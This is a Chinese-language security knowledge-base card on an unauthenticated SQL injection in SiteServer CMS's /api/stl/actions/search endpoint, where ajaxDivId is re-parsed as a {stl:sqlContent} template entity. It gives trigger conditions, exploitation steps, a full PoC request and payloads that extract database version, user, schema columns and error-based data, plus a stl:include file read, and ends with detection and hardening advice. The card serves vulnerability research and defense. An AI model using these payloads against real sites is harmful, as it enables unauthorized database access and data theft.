---
id: web-generic-sqli-siteserver-stl-search-ajaxdivid-second-parse-sql-injection
title: SiteServer CMS 检索分页接口 /api/stl/actions/search：ajaxDivId 拼进 onclick 后再被模板二次解析成 {stl:sqlContent} 实体，queryString 直达 ExecuteScalar<string> 的前台 SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: siteserver-stl-template-second-parse-ajaxdivid-sqli
tags:
- sqli
- mysql
- siteserver
- dotnet
- stl-template
- template-injection
- second-parse
- entity-expansion
- unauthenticated
- ast-whitelist-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1547
  verified_at: '2026-12-25T19:01:19+08:00'
  notes: 已对照原文与截图（图04 改 ajaxDivId 后响应 stlRedirecte_x8.0.45、图13 IV 0x12..0xEF 与 key 截 8 位、图14 sscms-stl-sign 前缀 HMAC-SHA256/Separator、图16 控制器 FilterXss 与 IsSqlBlocked 仅传 template、图19 正则、图61 concat 回显）核对：ajaxDivId 仅过 HTML 清洗→字符串插值→ToAttributesString 引号换单引号→ParseAsync 二次解析为 {stl:sqlContent} 实体→补尖括号→元素字典→StlSqlContent→ExecuteScalar<string>，同族接口对照与全部边界均与原文一致；原文未给具体版本号，卡未写 affected_versions 正确。未在本机复跑。
url: /docs/web/generic/sqli/web-generic-sqli-siteserver-stl-search-ajaxdivid-second-parse-sql-injection/
draft: false
kb_aliases:
- SiteServer STL 二次解析 SQL 注入
- SiteServer 前台 SQL 注入
- ajaxDivId SQL 注入
- stl:sqlContent 实体注入
- 检索分页接口注入
- 模板二次解析注入
- FilterXss 不拦 STL 语法
- stlRedirecte_x 回显
- '{stl:sqlContent queryString=...} 注入'
---

## 一句话结论

SiteServer CMS 前台 `POST /api/stl/actions/search`（`ActionsSearchController.Submit`，`[FromBody] StlSearchRequest`）中，`template` 会经过 `VerifiedDecrypt` 验签解密并接受 `StlSignUtils.IsSqlBlocked`（正则只查 `stl:sqlContent` 类标签）检查，但请求体里另一个明文参数 **`ajaxDivId` 只过 `StringUtils.FilterXss`（HTML 白名单清洗）**；它随后被 `GetClickStringInSearchPage` 以纯字符串插值拼进 `stlRedirect{ajaxDivId}({index})`，经 `ToAttributesString`（`"`→`'`）写进分页按钮的 `onclick` 属性，整个 `pagedBuilder` 又被 `ParseManager.ParseAsync` 做一次模板解析：`{stl:sqlContent queryString='select version()' type='x'}` 被实体正则抽成 `{stl:...}` 实体 → `Trim(' ','{','}')` 补尖括号变回 `<stl:sqlContent ... />` 元素 → 查元素字典进 `StlSqlContent.ParseAsync` → `queryString` 属性原样作为 SQL 交给 `DatabaseManager.GetString` 的 `connection.ExecuteScalar<string>(sqlString)`。结果回显在分页按钮的 `onclick="stlRedirecte_x8.0.45(2)"` 中（`stlRedirect` 后固定前缀 `e_x` + 查询结果）。检查集（template）与执行集（二次解析的 pagedBuilder）不是同一份字符串，ajaxDivId 在检查集里根本不存在——未登录即可用任意 `SELECT`（含 `@@datadir`、`information_schema`、`extractvalue` 报错）或 `{stl:include}` 等解析器认识的标签。

## 原理

- **入口与字段**：`StlSearchRequest` 含 `IsAllSites/SiteId/SiteName/SiteDir/SiteIds/ChannelIndex/ChannelName/ChannelIds/Groups/Type/Word/DateAttribute/DateFrom/DateTo/Since/PageNum/IsHighlight/IsDefaultDisplay/AjaxDivId/Template/Page`；其中 int/bool 字段在模型绑定阶段即被类型限制，`Word` 走的是参数化查询构造器（`OrWhereLike` 绑定参数），真正可控且能进模板的只有 `Template` 与 `AjaxDivId`。
- **控制器顺序（`ActionsSearchController.Submit`）**：
  1. `word` 为空且 `isDefaultDisplay` 为假 → 直接返回空（实际打时 `word=""`，必须带 `"isDefaultDisplay": true`）。
  2. `var ajaxDivId = StringUtils.FilterXss(request.AjaxDivId);`：`HtmlSanitizer` 按标签/属性/协议白名单清洗 HTML，只认 HTML 结构；`e_x{stl:sqlContent queryString="select version()" type="x"}` 里没有 `<`、没有标签、没有事件属性或 `javascript:`，进出一致。
  3. `template = _settingsManager.VerifiedDecrypt(request.Template);` 失败 / 或 `StlSignUtils.IsSqlBlocked(HttpContext.RequestServices, template)` 为真 → 统一返回“参数签名校验失败”。`IsSqlBlocked(..., params string[] templates)` 只对传入的 `template` 做正则 `@stl:\s*(page)?sql\s*contents?\b`（IgnoreCase）全文搜索；`stl:sqlContent`、`stl:sqlContents`、`stl:pageSqlContents`、变体空格都命中，配置项 `Stl:AllowSqlInDynamic=true` 可整体关掉。`params string[]` 本可传多段，但调用处只传了 `template`——缺的是把 `ajaxDivId` 一起传进去这一行。
  4. `pageIndex = request.Page - 1; if (pageIndex < 0) pageIndex = 0;`
- **模板分支**：`ParseRequestEntities(form, template)` → `ParseUtils.GetStlLabels(template)` 得 `stlLabelList`；`IsStlElementExists(StlPageContents.ElementName, stlLabelList)` 只匹配 `<stl:pageContents ` 或 `<stl:pageContents>`（`GetStlLabels` 把元素和 `{stl:...}` 实体混在同一个列表，但 `IsStlElementExists` 只看 `<` 开头），所以模板必须是真正的 `<stl:pageContents>` 元素。默认搜索结果模板 yes.html 含 `<stl:pageContents ... pageNum="22">` 与 `<stl:pageItems>` 下 `<stl:pageItem type="PageNavigation">`；第二个分支 `<stl:pageSqlContents>` 被 `IsSqlBlocked` 正则拦死（除非 `Stl:AllowSqlInDynamic=true`）。两个分支都不进则跳到末尾 `ParseAsync(contentBuilder)`，`ajaxDivId` 从未被使用，站点改过模板、删掉分页标签就打不了。
- **ajaxDivId 进 HTML 的两处落点**：`ReplacePageElementsInSearchPageAsync(pagedBuilder, stlLabelList, ajaxDivId, ...)` 处理 `<stl:pageItems>`/`<stl:pageItem>`；`ParsePageItemInSearchPageAsync` 取 `type` 等属性后进 `GetClickStringInSearchPage(type, ajaxDivId, index, currentPageIndex, pageCount)`，七个分支全是 `$"stlRedirect{ajaxDivId}({...})"` 字符串插值（首页 `1`、末页 `pageCount`、上一页 `currentPageIndex`、下一页 `currentPageIndex + 2`、PageNavigation `index`、PageSelect `this.options[this.selectedIndex].value`、PageGo `document.getElementById('page').value`）。默认 `listNum=9`、`listEllipsis="..."`、`hasLr=true`、`alwaysA=true`；同一 `clickString` 出现在循环里的 `linkAttributes["onclick"]=clickString`（经 `TranslateUtils.ToAttributesString` 把值里的 `"` 换成 `'`，再 `key="value"` 拼接）和循环外的省略号分支（直接 `onclick="{clickString}"` 原样拼）。
- **第二次解析**：分支末尾 `await _parseManager.ParseAsync(pagedBuilder, string.Empty, false)` 把拼好的整段 HTML（模板外壳 + 结果列表 + 分页条，内嵌 `ajaxDivId`）再解析一遍。`ParseAsync → ParseTemplateContentAsync → ReplaceStlElementsAsync`（先扫 `<stl:...>` 元素）`→ ReplaceStlEntitiesAsync`（再扫实体）。`ParseUtils.GetStlEntities(content)` 先用 `RegexStlElement` 把 `<stl:...>` 整段删掉，再用 `RegexStringAll`（`\{stl\.[^{}]*\}|\{stl:[^{}]*\}|\{content\.[^{}]*\}|...|\{sql\.[^{}]*\}`，`Singleline | IgnoreCase`）匹配实体；`[^{}]*` 令实体内部不能出现 `{`/`}`（要输出花括号写 `CHAR(123)`/`CHAR(125)`）。
- **实体 → 元素 → SQL**：`ParseStlEntityAsync` 的 `GetEntityType`（ToLower+Trim）对 `{stl:` 前缀返回 `StlElement`（原样不改写），进 `StlElementEntities.ParseAsync`：置 `ContextInfo.IsStlEntity = true`，`var stlElement = $"<{stlEntity.Trim(' ', '{', '}')} />";` → `<stl:sqlContent queryString='select version()' type='x' />`，`ParseInnerContentAsync` 递归解析 → `ReplaceStlElementsAsync → ParseStlElementAsync`：`HtmlAgilityPack` 解析标签（元素名小写 `stl:sqlcontent`，属性值去引号），查 `ElementsToParseDic` 得 `StlSqlContent.ParseAsync`（字典约 45 个元素，SQL 类只有 `sqlContent`/`sqlContents`，另有 `stl:include`/`stl:file` 等）。
- **StlSqlContent.ParseAsync**：遍历属性（可识别的键 21 个），`queryString` → `await parseManager.ReplaceStlEntitiesForAttributeValueAsync(value)`（属性值里若还有 `{...}` 会再展开一次）；`type` → `ToLower`。分支：`if (parseManager.ContextInfo.IsStlEntity && string.IsNullOrEmpty(type))` 走 `GetRows(databaseType, connectionString, queryString)` 取第一行（返回对象，形如 `[{"value":"8.0.45"}]`）；否则走 `Parse(parseManager, connectionString, queryString, ...)`：`StlSqlContent.Parse` 调 `parseManager.DatabaseManager.GetString(connectionString, queryString)` → `using (var connection = GetConnection(connectionString)) { value = connection.ExecuteScalar<string>(sqlString); }`（Dapper，无参数化、无占位符），返回值再经 `leftText/rightText/length/...` 等后处理（默认关闭）。`type="x"` 的 `x` 无业务含义，只用于让 `string.IsNullOrEmpty(type)` 为假、跳过 JSON 分支并强制走字符串回显；`connectionString` 属性可覆盖默认连接串（原文未用）。
- **回显**：`clickString` 变成 `stlRedirecte_x8.0.45(2)` 写入 `<a ... onclick="stlRedirecte_x8.0.45(2)">[2]</a>`，用 `re.findall(r'stlRedirecte_x(.*?)\(\d+\)', body)` 取值（`e_x` 是 ajaxDivId 自带前缀 + 结果）。
- **为什么 ×FilterXss× 和验签都挡不住**：签名保护的是 `template` 完整性，密文本身随检索页 `var parameters = {...}` 明文发给每个访客（DES 密钥截断 8 字符、IV 固定 `{0x12,0x34,0x56,0x78,0x90,0xAB,0xCD,0xEF}`、HMAC-SHA256 密钥 `SHA256("sscms-stl-sign:"+SecurityKey)`、`. `分隔 64 位 hex，`FixedTimeEquals` 校验），不登录也能从源码抄一次原样重用；验签和解密只跑 `template`。`IsSqlBlocked` 只在请求入口对 `template` 做文本搜索，拦不住之后才被拼进来的 STL 语法；`FilterXss` 管 HTML 结构、不管 STL 语法。三者各自成立，串起来报文在「检查集」里只有 template，在「执行集」里才多出 ajaxDivId。
- **同族接口对照**：`/api/stl/actions/dynamic`（`template = StlDynamic.GetDynamicInfo(...request.Value...).YesTemplate`，同一个 template 过 `IsSqlBlocked` 后 `StlDynamic.ParseDynamicAsync`）、`/api/stl/actions/pagecontents`（`VerifiedDecrypt(request.StlPageContentsElement)` 后对同一字符串 `IsSqlBlocked`，再用它 `ParseAsync`）、`/api/stl/actions/more`（与 search 几乎同代码，`template = VerifiedDecrypt(request.Template)` + `IsSqlBlocked`，但没有 ajaxDivId）——校验对象与执行对象是同一个；只有 search 多了一个既不参与签名/解密、也不进黑名单的 `ajaxDivId`。

## 触发条件

- 目标为存在该代码路径的 SiteServer CMS（`ActionsSearchController.Submit` 对 `[FromBody] StlSearchRequest`；接口为前台 `/api/stl/actions/search`，未认证可调用）。
- 模板外壳里保留 `<stl:pageContents>` 与带 `type="PageNavigation"`（或其它会输出 onclick 的 pageItem）的 `<stl:pageItems>`——默认检索结果模板 yes.html 满足；改过模板删了分页标签的站点不成立。
- 请求带合法 `template`：从检索页 HTML 源码 `var parameters = {...}` 原样抄（服务端生成、已签名、公开发给访客；固定 IV 让同一明文每次同密文），无需登录或破解。
- 请求 `word` 为空时必须 `"isDefaultDisplay": true`（否则首行直接返回空）；`page` 满足 `pageIndex = page - 1`（负数按 0）落在 `[0, pageCount-1]`，例如 `page: 0`。
- `pageNum` 请求值 > 0 时覆盖模板的 `pageNum="22"`（不写用常量 25）；模板未含 SQL 类标签或 `Stl:AllowSqlInDynamic` 未开启（后者开启反而放开 `<stl:pageSqlContents>` 分支）。
- 数据库被 MySQL（`select version()` 得 8.0.45）；注入裸 SQL 经 `ExecuteScalar<string>`，只返回首行首列字符串（多列需 `concat`，多行需 `group_concat`）。

## 利用步骤

1. 打开前台检索页，查看 HTML 源码 `var parameters = {...}`（或直接重放一次真实检索请求），拿到 `siteId`、`ajaxDivId`（`e_<hex>`）和 `template`（`<密文>`.`<64位hex签名>`）。
2. 构造 `POST /api/stl/actions/search` 的 JSON：把 `ajaxDivId` 换成 `e_x{stl:sqlContent queryString="select version()" type="x"}`（外层 `e_x` 是为了让回显锚点变成 `stlRedirecte_x`），`word` 留空、`isDefaultDisplay: true`、`page: 0`。
3. 发送请求（200）：响应分页按钮变成 `<a ... onclick="stlRedirecte_x8.0.45(2)">[2]</a>`，用 `re.findall(r'stlRedirecte_x(.*?)\(\d+\)', body)` 取结果。
4. 取多列：把 `queryString` 换成 `select concat(database(),CHAR(124),version(),CHAR(124),current_user())`（`CHAR(124)` 是 `|`；不能写 `'|'`，见边界）；读系统变量：`select @@datadir`、`@@hostname`、`@@basedir`、`@@secure_file_priv`；数记录：`select count(*) from pfx_user`。
5. 无 `where` 取列名：`select group_concat(if(table_name=0x706678...,column_name,NULL)) from information_schema.columns`（表名十六进制字面量，`group_concat` 跳过 `NULL`）。
6. 报错带数据：`select extractvalue(1,concat(CHAR(58),version()))`；查询异常时 200 响应里出现 HTML 注释 `<!-- stl:sqlcontent error: Table '<库>.nope_table_xyz' doesn't exist stl: <stl:sqlContent queryString='select * from nope_table_xyz' type='x' /> -->`（来自 `ParseStlElementAsync` 内层 catch），同时写入 `ErrorLog` 表。
7. 换标签：`e_x{stl:include file=/index.html}` 同样被二次解析执行（读取站点文件），说明只要解析器认元素，ajaxDivId 就能调；`{stl:sqlContents}`、`stl:pageSqlContents` 等同理（后者受 `IsSqlBlocked` 约束除非配置放开）。
8. 若 `type` 为空：`e_x{stl:sqlContent queryString="select version()"}` 走 `GetRows` 分支，回显 `[{"value":"8.0.45"}]`（可用但不如字符串分支好嵌入）。

## PoC

请求（`template` 用页面抄来的原值，密文省略为占位）：

```json
POST /api/stl/actions/search HTTP/1.1
Host: <target>
Content-Type: application/json

{
  "isAllSites": false,
  "siteId": 728,
  "siteName": "", "siteDir": "", "siteIds": "",
  "channelIndex": "", "channelName": "", "channelIds": "",
  "groups": "",
  "type": "title",
  "word": "",
  "dateAttribute": "AddDate",
  "dateFrom": "", "dateTo": "", "since": "",
  "pageNum": 0,
  "isHighlight": false,
  "isDefaultDisplay": true,
  "ajaxDivId": "e_x{stl:sqlContent queryString=\"select version()\" type=\"x\"}",
  "template": "<页面 var parameters 中的密文>.<64位hex签名>",
  "page": 0
}
```

响应（200，节选）：

```html
<a href="javascript:;" onclick="stlRedirecte_x8.0.45(2)">[2]</a>
```

取数 payload（把 `ajaxDivId` 的 `{stl:sqlContent queryString="..." type="x"}` 内层替换即可）：

```text
e_x{stl:sqlContent queryString="select concat(database(),CHAR(124),version(),CHAR(124),current_user())" type="x"}
e_x{stl:sqlContent queryString="select group_concat(if(table_name=0x706678...,column_name,NULL)) from information_schema.columns" type="x"}
e_x{stl:sqlContent queryString="select extractvalue(1,concat(CHAR(58),version()))" type="x"}
e_x{stl:include file=/index.html}
```

回显提取：`re.findall(r'stlRedirecte_x(.*?)\(\d+\)', body)`。原文未给站点具体版本号；本机未复跑。

## 变体与关联

- [[web-generic-sqli-mysql-nowhere-aggregate-sum-groupconcat-waf-bypass]]：本文同源的取数与 WAF 绕过（`sum(col=CHAR(...))`、`group_concat(if(...))`、`limit offset`、`extractvalue` 报错、WAF 放行/拦截探测表）。
- [[defense-hardening-stl-template-second-parse-check-execute-set-mismatch]]：加固卡（校验集覆盖执行集、ajaxDivId 白名单入 `IsSqlBlocked`、禁二次解析/最小权限等四层）。
- 变体（同族接口）：`/api/stl/actions/more` 是 search 的复制版但没有 ajaxDivId（校验与执行同一份 → 无此洞）；`/api/stl/actions/dynamic`、`/api/stl/actions/pagecontents` 同样执行 `VerifiedDecrypt` 结果并与 `IsSqlBlocked` 对象一致。
- 变体（同请求第二条解析路径）：`<stl:pageSqlContents>` 分支同样会把 ajaxDivId 拼进 HTML，但该模板名本身命中 `IsSqlBlocked` 正则，`Stl:AllowSqlInDynamic` 非真时走不到；`stl:include`/`stl:file` 等非 SQL 元素在二次解析后同样可被 ajaxDivId 调起。
- 关联：[[web-generic-sqli-siteserver-ajaxcmsservice-gettitles-union-admin]]（SiteServer `ajaxCmsService.aspx GetTitles` 的 title UNION 注入）、[[web-generic-sqli-siteserver-cve-2021-42655-librarytext-udf]]（`libraryText/list` keyword 堆叠注入写 UDF）、[[web-generic-sqli-siteserver-admin-multi-point-blind]]（后台多处盲注）、[[web-dotnet-siteserver-webconfig-connectionstring-des-decrypt-sa]]（同产品 web.config 连接串 DES 解密）。本条的区别是：注入不来自某个 SQL 参数，而来自模板引擎二次解析出的 `{stl:sqlContent queryString=...}` 实体，且接口是前台未认证。
- 边界：实体正则 `[^{}]*` 不允许 `{}`；`ToAttributesString` 把值里的 `"` 换成 `'` 后属性以单引号定界，导致 SQL 中不能再出现单引号（字符串常量只能用 `CHAR(...)`）；`type` 必须非空（如 `x`）才走字符串回显分支；`page` 落不进 `[0,pageCount-1]` 不回显；模板缺 `<stl:pageContents>`/`<stl:pageItem>` 或不满足 `currentPageIndex + 1 != index` 的循环渲染条件则不触发；`ExecuteScalar<string>` 对 `byte[]` 列（二进制/image）抛 `InvalidCastException`（异常以 HTML 注释回显）。
- 变体：sqlString 无 `@p0` 占位符、`DatabaseManager.GetString` 直接 `connection.ExecuteScalar<string>(sqlString)`；`connectionString` 属性可指定别的连接串（原文未测试）；`Stl:AllowSqlInDynamic=true` 时第二分支 `<stl:pageSqlContents>` 也可走（本卡未展开）。

## 检测与防御

- **不要对拼接后的 HTML 再做模板解析**：`ParseAsync(pagedBuilder)` 之前应把插值内容视作不可信文本（HTML 属性编码/白名单），或改为先解析模板、再对每个输出位置做转义替换；拼入的数据不应被重新喂给 `ParseStlElements`/`ParseStlEntities`。
- **校验集覆盖执行集**：检查不能只对 `template` 做；`IsSqlBlocked` 的 `params string[]` 应把 `ajaxDivId`（以及其他拼接回模板的字段）一起传入；`ajaxDivId` 按真实格式白名单（如 `^e_[0-9a-f]+$`），而不是仅 `FilterXss`。同文件里已有 `FilterSqlAndXss`（先 `FilterSql` 再 XSS），控制器只用了 `FilterXss`。
- **别把 HTML 清洗当 SQL/模板过滤**：`HtmlSanitizer` 对不含标签的 `{stl:...}` 文本无效；`FilterXss`/`IsSqlBlocked` 的名字和调用点要按真实威胁模型重新分配。
- **模板引擎最小权限**：未认证动态模板渲染禁用或限制 `stl:sqlContent`/`stl:sqlContents`/`stl:pageSqlContents`/`stl:include`/`stl:file` 等危险元素；`DatabaseManager.GetString` 这类 `ExecuteScalar<string>(sqlString)` 只允许白名单 SQL 或走参数化；数据库账号用只读、最小权限。
- **配置**：`Stl:AllowSqlInDynamic` 不应为 true（否则 `pageSqlContents` 分支也放开）。
- **检测**：请求 `ajaxDivId` 含 `{stl:`/`stl:sqlContent`/`{stl:include` 等；响应出现异常字符串 `stlRedirecte_x` 后跟非常规内容（非 `e_x` 后空值）；SQL 异常注释 `<!-- stl:sqlcontent error: ... -->` 出现在 200 响应；`ErrorLog` 表出现 `stl:sqlcontent` 异常记录；同一来源对 `/api/stl/actions/search` 高频请求并替换 ajaxDivId；WAF 可拦 `{stl:` 与 `stl:sqlContent`，但需覆盖大小写与实体/元素两种形态（`{stl:sqlContent}` 里的 `stl:` 前缀）。
